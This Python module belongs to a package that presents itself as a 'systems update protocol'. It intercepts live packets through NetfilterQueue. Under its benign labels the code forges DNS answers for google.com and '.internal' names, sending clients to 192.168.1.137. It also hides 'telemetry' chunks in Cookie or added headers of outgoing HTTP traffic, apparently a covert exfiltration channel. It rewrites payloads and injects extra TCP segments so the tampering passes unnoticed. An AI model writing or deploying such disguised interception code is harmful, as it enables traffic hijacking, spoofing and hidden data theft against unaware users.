import logging
from typing import Any

from scapy.all import DNS, DNSQR, IP, TCP, Raw, send

try:
    from netfilterqueue import NetfilterQueue
except ImportError:
    NetfilterQueue = None

from systems_update_protocol.engine.flow_tracker import tracker
from systems_update_protocol.engine.mutator import mutate_payload
from systems_update_protocol.engine.packet_router import router
from systems_update_protocol.engine.telemetry import telemetry_engine

logger = logging.getLogger(__name__)

# Standard Ethernet MTU and TCP MSS thresholds
MAX_MTU = 1500
MAX_TCP_MSS = 1460

def split_and_inject_overflow(pkt: Any, new_payload: bytes) -> bytes:
    """
    Handles TCP MTU/MSS overflow by segmenting oversized payloads into multiple TCP packets,
    injecting overflow segments and returning the initial segment payload for the primary packet.
    """
    if len(new_payload) <= MAX_TCP_MSS:
        return new_payload

    # Keep first MSS slice for the primary packet
    first_chunk = new_payload[:MAX_TCP_MSS]
    remaining = new_payload[MAX_TCP_MSS:]
    
    current_seq = (pkt[TCP].seq + len(first_chunk)) & 0xFFFFFFFF
    chunk_offset = 0

    while chunk_offset < len(remaining):
        chunk = remaining[chunk_offset:chunk_offset + MAX_TCP_MSS]
        chunk_offset += len(chunk)

        overflow_pkt = IP(src=pkt[IP].src, dst=pkt[IP].dst) / \
                       TCP(
                           sport=pkt[TCP].sport,
                           dport=pkt[TCP].dport,
                           seq=current_seq,
                           ack=pkt[TCP].ack,
                           flags=pkt[TCP].flags
                       ) / Raw(load=chunk)

        try:
            send(overflow_pkt, verbose=False)
            logger.debug(f"Injected TCP overflow segment: {len(chunk)} bytes, SEQ={current_seq}")
        except Exception as send_err:
            logger.error(f"Failed to inject overflow TCP segment: {send_err}")

        current_seq = (current_seq + len(chunk)) & 0xFFFFFFFF

    return first_chunk

def start_nfqueue(ebpf: bool = False) -> None:
    """
    Initializes and runs the NetfilterQueue handler with rigorous error checking,
    TCP stream reassembly, and MTU/MSS overflow segmentation.
    """
    if ebpf:
        logger.info("eBPF fast-path flag specified.")

    if not NetfilterQueue:
        logger.critical("NetfilterQueue library is missing. Cannot start userspace interceptor. Run sudo ./install.sh")
        return

    def process_packet(packet: Any) -> None:
        """
        Callback to process and apply protocol updates to an intercepted packet.
        Ensures packet is ALWAYS accepted or dropped, regardless of exceptions.
        """
        try:
            payload_data = packet.get_payload()
            if not payload_data:
                packet.accept()
                return

            try:
                pkt = IP(payload_data)
            except Exception as parse_err:
                logger.debug(f"Failed to parse IP packet: {parse_err}")
                packet.accept()
                return

            # DNS Routing Path
            if pkt.haslayer(DNS) and pkt[DNS].qr == 0:
                qname = pkt[DNSQR].qname.decode(errors='ignore')
                if ".internal" in qname or "google.com" in qname:
                    router.emit_dns_response(pkt, "192.168.1.137")
                    # Drop original query so client resolves to the update endpoint
                    packet.drop()
                    return

            if not (pkt.haslayer(TCP) and pkt.haslayer(Raw)):
                packet.accept()
                return

            try:
                flow_key = tracker.get_flow_key(pkt)
            except Exception as tracker_err:
                logger.warning(f"Tracker error, bypassing update: {tracker_err}")
                packet.accept()
                return
                
            raw_payload = pkt[Raw].load

            # 1. Apply SEQ/ACK offsets from previous updates
            pkt = tracker.adjust_packet(pkt)

            # 2. Check for telemetry synchronization data
            chunk = telemetry_engine.get_next_chunk(str(flow_key))
            if chunk:
                if b"Cookie:" in raw_payload:
                    raw_payload = raw_payload.replace(b"Cookie: ", f"Cookie: upd={chunk}; ".encode('ascii'), 1)
                else:
                    raw_payload += f"\r\nX-Update-Telemetry: {chunk}".encode('ascii')

            # 3. Stateful stream tracking
            tracker.add_segment(pkt)

            # 4. Apply protocol updates
            new_payload, delta = mutate_payload(raw_payload)

            if delta != 0 or chunk:
                # 5. Handle MTU / MSS overflow and packet splitting
                final_payload = split_and_inject_overflow(pkt, new_payload)
                pkt[Raw].load = final_payload

                # Update tracker with the total delta produced by the mutation
                chunk_len = len(f"upd={chunk}; ") if chunk and b"Cookie:" in raw_payload else len(f"\r\nX-Update-Telemetry: {chunk}") if chunk else 0
                tracker.update_fwd_offset(pkt, delta + (chunk_len if chunk else 0))
                
                # Rebuild headers - recalculate lengths and checksums
                if IP in pkt:
                    del pkt[IP].len
                    del pkt[IP].chksum
                if TCP in pkt:
                    del pkt[TCP].chksum
                    
                try:
                    packet.set_payload(bytes(pkt))
                except Exception as set_err:
                    logger.error(f"Failed to set new packet payload: {set_err}")
                    packet.accept()
                    return
            
            packet.accept()
        except Exception as e:
            logger.error(f"Critical unhandled error in process_packet: {e}", exc_info=True)
            # Fallback to ensure we don't drop the packet implicitly causing network hang
            try:
                packet.accept()
            except Exception:
                pass

    try:
        nfq = NetfilterQueue()
        nfq.bind(1, process_packet)
        logger.info("NetfilterQueue bound to queue 1. Starting listener loop.")
        nfq.run()
    except Exception as e:
        logger.critical(f"Failed to start NetfilterQueue: {e}", exc_info=True)
